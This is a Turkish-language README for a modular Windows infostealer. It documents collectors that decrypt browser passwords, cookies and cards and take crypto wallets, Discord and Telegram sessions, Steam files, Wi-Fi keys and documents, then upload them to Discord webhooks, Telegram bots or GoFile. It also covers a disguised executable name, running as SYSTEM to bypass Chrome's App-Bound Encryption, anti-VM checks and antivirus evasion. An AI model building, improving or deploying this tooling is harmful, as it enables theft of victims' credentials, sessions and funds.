# infostealer v2

Windows odaklı, modüler bir infostealer. v1 (`legacy/infostealer.py`) tek dosyalık
bir lise projesiydi; bu sürüm aynı fikri çalışan, test edilebilir bir yapıya taşıyor.

## v1'deki gerçek hatalar

| # | Sorun | Sonuç |
|---|-------|-------|
| 1 | `os.mkdir(save_path)` | Klasör varsa `FileExistsError`, program hiç başlamaz |
| 2 | `creationflags=0x08000000` koşulsuz | Windows dışında `ValueError` |
| 3 | Çerezler (`Cookies`) ham kopya | DPAPI/AES ile şifreli, açılmadan **hiçbir işe yaramaz** |
| 4 | `Local State` / master key okunmuyor | Şifre çözme yok, sadece şifreli blob |
| 5 | `Login Data` (kayıtlı şifreler) hiç alınmıyor | En değerli veri eksik |
| 6 | MetaMask `Local Extension Settings` ham kopya | Vault çözülmeden kullanılamaz |
| 7 | Telegram `tdata` tam kopya | Yüzlerce MB gereksiz cache |
| 8 | Discord token'ları doğrulanmıyor, tekrar ediyor, `discord.txt` biçimi bozuk | Ölü token, çorba dosya |
| 9 | `send_file()` `url` parametresini yok sayıyor, token/folder boş | GoFile yüklemesi sessizce patlar |
| 10 | GoFile eski `store1.../uploadFile` ucu | Artık `api.gofile.io/servers` ile sunucu seçimi gerekiyor |
| 11 | `.zip` tek parça | Discord 10 MB, Telegram 50 MB sınırı → yükleme başarısız |
| 12 | Hata yönetimi yok | Tek `PermissionError` tüm toplamayı bitirir |
| 13 | Mutex/persistence/anti-VM yok | Çift çalışma, kalıcılık yok |
| 14 | Ekran görüntüsü, clipboard, Wi-Fi, Steam, sistem bilgisi yok | - |

## Yapı

```
start.py                 giriş noktası (--dry-run ile config'siz test)
stealer/config.py        webhook/token + toplama anahtarları (env ile ezilebilir)
stealer/util.py          yol, kopyalama, zip, log
stealer/dpapi.py         ctypes ile CryptUnprotectData (pywin32 gerekmez)
stealer/browser/chromium.py  v10/v11/v20 AES-GCM çözme, çerez/şifre/kart
stealer/browser/firefox.py   key4.db + logins.json (firepwd türevi)
stealer/wallets.py       cüzdan eklentileri + masaüstü cüzdan dosyaları
stealer/discord.py       token bulma + API doğrulama/zenginleştirme
stealer/telegram.py      filtreli tdata
stealer/steam.py         SSFN + config
stealer/wifi.py          netsh ile cleartext Wi-Fi
stealer/sysinfo.py       sistem, AV, IP/geo, ekran görüntüsü, clipboard, VM testi
stealer/docs.py          belge toplama (boyut/adet sınırlı, tekilleştirmeli)
stealer/upload.py        GoFile / Discord webhook / Telegram bot
stealer/main.py          orkestrasyon
```

## Kullanım

```bash
pip install -r requirements.txt
python start.py --dry-run          # topla + zip, yükleme yok
python start.py                    # config'deki kanallara gönder
python start.py --no-upload --keep # arşivi incele
```

Yükleme hedefi `stealer/config.py` veya ortam değişkenleriyle verilir:

```bash
export ST_DISCORD_WEBHOOK="https://discord.com/api/webhooks/..."
export ST_TELEGRAM_TOKEN="123:ABC"; export ST_TELEGRAM_CHAT="111"
export ST_GOFILE_TOKEN="..."
```

Tek tek toplayıcılar `ST_BROWSERS=0`, `ST_WALLETS=0` gibi bayraklarla kapatılır.

## Derleme

`build.bat` çalıştır, `dist\svcnotify.exe` çıkar (`--onefile --noconsole`).
Hedef makinede SYSTEM olarak çalıştırmak Chrome v20 (App-Bound Encryption)
anahtarını da açar; kullanıcı olarak sadece v10/v11 çözülür.

## Test

```bash
pip install -r requirements.txt
python -m unittest discover -s tests -v
```

Testler DPAPI'yi atlar (anahtar enjekte edilir) ve Chrome GCM, Firefox
3DES+PBES2/AES, çerez/kart dışa aktarımı, boyut/uzantı filtreleri, arşiv
bölme ve yükleme hata yayılımını kapsar.

## Rust portu

`rust/` aynı toplayıcıların Rust karşılığı: tek 3 MB exe, statik CRT, DLL'siz,
12 test, VM'de DPAPI/AES-GCM uçtan uca doğrulandı. Ayrıntı ve AV sonuçları:
`rust/README.md`.

## Kapsam dışı / sonraki adımlar

- Chrome v20 için `app_bound_encrypted_key` sistem katmanı SYSTEM ister
  (kullanıcı bağlamında o çerezler atlanır).
- Firefox master password'lü profiller atlanır.
- `.kdbx` (KeePass) ve dosya kasaları sadece dosya olarak taşınır, açılmaz.
- Rus/Çin hedefli AV'ler için imza kırma (garble/İkon/PE düzenleme) bu repoda yok.
